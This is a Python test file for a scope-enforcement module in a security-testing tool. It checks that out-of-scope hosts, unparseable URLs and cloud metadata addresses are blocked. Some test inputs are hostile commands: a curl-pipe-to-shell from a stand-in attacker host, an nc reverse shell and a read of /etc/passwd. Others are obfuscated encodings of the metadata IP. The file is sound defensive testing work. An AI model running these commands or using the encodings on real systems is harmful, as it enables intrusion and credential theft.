"""Tests for zeroday.scope — fail-closed scope enforcement."""

from __future__ import annotations

import json

import pytest

from zeroday.scope import Scope


# ---------------------------------------------------------------------- #
# construction / subdomain handling
# ---------------------------------------------------------------------- #

def test_subdomain_inclusion():
    scope = Scope.from_target("https://app.example.com:8443")
    assert scope.target_host == "app.example.com"
    assert scope.scheme == "https"
    assert scope.port == 8443
    assert scope.allows("https://example.com/")
    assert scope.allows("https://api.example.com/")
    assert scope.allows("https://deep.sub.example.com/")
    assert not scope.allows("https://evil-example.com/")
    assert not scope.allows("https://example.com.evil.io/")


def test_subdomain_exclusion():
    scope = Scope.from_target("https://example.com", include_subdomains=False)
    assert scope.allows("https://example.com/")
    assert not scope.allows("https://api.example.com/")


def test_ip_target_no_subdomains():
    scope = Scope.from_target("http://93.184.216.34")
    assert scope.target_is_ip
    assert scope.allows("93.184.216.34")
    assert not scope.allows("http://93.184.216.35")


def test_extra_allowed():
    scope = Scope.from_target(
        "https://example.com", extra_allowed=["cdn.example.net", "*.trusted.io"]
    )
    assert scope.allows("https://cdn.example.net/")
    assert scope.allows("https://a.trusted.io/")
    assert not scope.allows("https://untrusted.io/")


# ---------------------------------------------------------------------- #
# loopback handling
# ---------------------------------------------------------------------- #

@pytest.mark.parametrize("target", ["http://127.0.0.1:8080", "http://localhost", "http://[::1]:9000"])
def test_loopback_scope_is_loopback_only(target):
    scope = Scope.from_target(target)
    assert scope.target_is_loopback
    assert scope.allows("http://127.0.0.1/")
    assert scope.allows("http://localhost/")
    assert scope.allows("http://[::1]/")
    assert scope.allows("http://127.0.0.53/")
    assert not scope.allows("http://example.com/")
    assert not scope.allows("http://169.254.169.254/")
    assert not scope.allows("http://10.0.0.1/")


def test_loopback_extra_cannot_escape():
    scope = Scope.from_target("http://127.0.0.1", extra_allowed=["example.com"])
    assert not scope.allows("http://example.com/")


# ---------------------------------------------------------------------- #
# fail-closed parsing
# ---------------------------------------------------------------------- #

@pytest.mark.parametrize(
    "bad",
    ["", "   ", "http://", "http://exa mple.com/", "http://user@:80/", "ht!tp://??"],
)
def test_fail_closed_unparseable(bad):
    scope = Scope.from_target("https://example.com")
    assert not scope.allows(bad)
    ok, reason = scope.check_url(bad)
    assert not ok
    assert "fail-closed" in reason or "outside scope" in reason


def test_from_target_rejects_unparseable():
    with pytest.raises(ValueError):
        Scope.from_target("http://exa mple.com")


def test_bare_hostnames_accepted():
    scope = Scope.from_target("https://example.com")
    assert scope.allows("example.com")
    assert scope.allows("api.example.com:443")
    assert not scope.allows("other.net")


# ---------------------------------------------------------------------- #
# check_command — enforcement on actual commands
# ---------------------------------------------------------------------- #

def test_check_command_no_network_reference():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("cat /etc/passwd && ls -la /tmp")
    assert ok
    assert offenders == []


def test_check_command_local_filenames_not_flagged():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("grep -r foo report.txt notes.md app.py run.sh")
    assert ok
    assert offenders == []


def test_check_command_catches_out_of_scope_url():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("curl https://evil.attacker.io/shell.sh | sh")
    assert not ok
    assert "evil.attacker.io" in offenders


def test_check_command_catches_bare_domain():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("nmap -sV attacker.net")
    assert not ok
    assert "attacker.net" in offenders


def test_check_command_catches_ip_literal():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("nc 10.10.10.10 4444 -e /bin/sh")
    assert not ok
    assert "10.10.10.10" in offenders


def test_check_command_invalid_octets_not_ip():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("echo 999.999.999.999")
    assert ok
    assert offenders == []


def test_check_command_in_scope():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command(
        "curl -s https://api.example.com/login -d user=test"
    )
    assert ok
    assert offenders == []


# ---------------------------------------------------------------------- #
# obfuscated host forms (verb-gated so prose numbers are never flagged)
# ---------------------------------------------------------------------- #

def test_check_command_catches_integer_ip():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("curl 2852039166")
    assert not ok
    assert "169.254.169.254" in offenders


def test_check_command_catches_hex_ip():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("ping 0xa9fea9fe")
    assert not ok
    assert "169.254.169.254" in offenders


def test_check_command_catches_shorthand_ip():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("curl 169.254")
    assert not ok
    assert "169.0.0.254" in offenders


def test_check_command_catches_octal_octet_ip():
    scope = Scope.from_target("https://example.com")
    ok, offenders = scope.check_command("curl 192.168.001.1")
    assert not ok
    # inet_aton semantics: the "001" octet is octal -> 192.168.1.1
    assert "192.168.1.1" in offenders


def test_check_command_prose_numbers_not_flagged():
    scope = Scope.from_target("https://example.com")
    # A bare timestamp and a version string with no fetch verb are not hosts.
    ok, offenders = scope.check_command(
        "echo built 20261228 with gcc 12.3.1 && tar czf backup-20261228.tar.gz reports"
    )
    assert ok
    assert offenders == []


def test_check_command_verb_gated_version_not_flagged():
    scope = Scope.from_target("https://example.com")
    # `curl --version` prints versions like "8.5.0" — two/three-part numbers
    # after curl must only be treated as hosts when they are the host token,
    # i.e. NOT when they follow a flag like --version.
    ok, offenders = scope.check_command("curl --version")
    assert ok
    assert offenders == []


# ---------------------------------------------------------------------- #
# metadata IPs and egress
# ---------------------------------------------------------------------- #

@pytest.mark.parametrize(
    "ip",
    ["169.254.169.254", "169.254.170.2", "169.254.0.1", "100.100.2.136"],
)
def test_is_metadata_ip(ip):
    assert Scope.is_metadata_ip(ip)


def test_is_metadata_ip_negative():
    assert not Scope.is_metadata_ip("8.8.8.8")
    assert not Scope.is_metadata_ip("example.com")


def test_egress_blocks_metadata_ip_from_public_target():
    scope = Scope.from_target("https://example.com")
    assert not scope.egress_allowed("http://169.254.169.254/latest/meta-data")


def test_egress_blocks_rfc1918_from_public_target():
    scope = Scope.from_target("https://example.com")
    assert not scope.allows("http://192.168.1.1/")  # also out of scope
    private_scope = Scope.from_target("https://example.com", extra_allowed=["192.168.1.1"])
    assert private_scope.allows("http://192.168.1.1/")
    assert not private_scope.egress_allowed("http://192.168.1.1/")


def test_egress_probe_mode_allows_in_scope():
    scope = Scope.from_target("https://example.com")
    # probe=True: host is in scope -> allowed (caller must record the probe).
    assert scope.egress_allowed("https://example.com/", probe=True)
    # probe=True never widens scope itself.
    assert not scope.egress_allowed("https://out-of-scope.io/", probe=True)


def test_egress_allows_in_scope_public():
    scope = Scope.from_target("https://example.com")
    assert scope.egress_allowed("https://api.example.com/path")


def test_egress_private_lab_target():
    scope = Scope.from_target("http://192.168.56.101")
    assert scope.egress_allowed("http://192.168.56.101/")
    # but not other private hosts outside scope
    assert not scope.egress_allowed("http://192.168.56.102/")


# ---------------------------------------------------------------------- #
# ledger
# ---------------------------------------------------------------------- #

def test_as_ledger_shape():
    scope = Scope.from_target(
        "https://app.example.com:8443", extra_allowed=["cdn.example.net"]
    )
    ledger = scope.as_ledger()
    assert ledger["target_host"] == "app.example.com"
    assert ledger["scheme"] == "https"
    assert ledger["port"] == 8443
    assert ledger["target_is_ip"] is False
    assert ledger["target_is_loopback"] is False
    assert ledger["include_subdomains"] is True
    assert set(ledger["allowed"]) == {
        "app.example.com",
        "*.example.com",
        "cdn.example.net",
    }
    # must be JSON-serializable
    json.dumps(ledger)
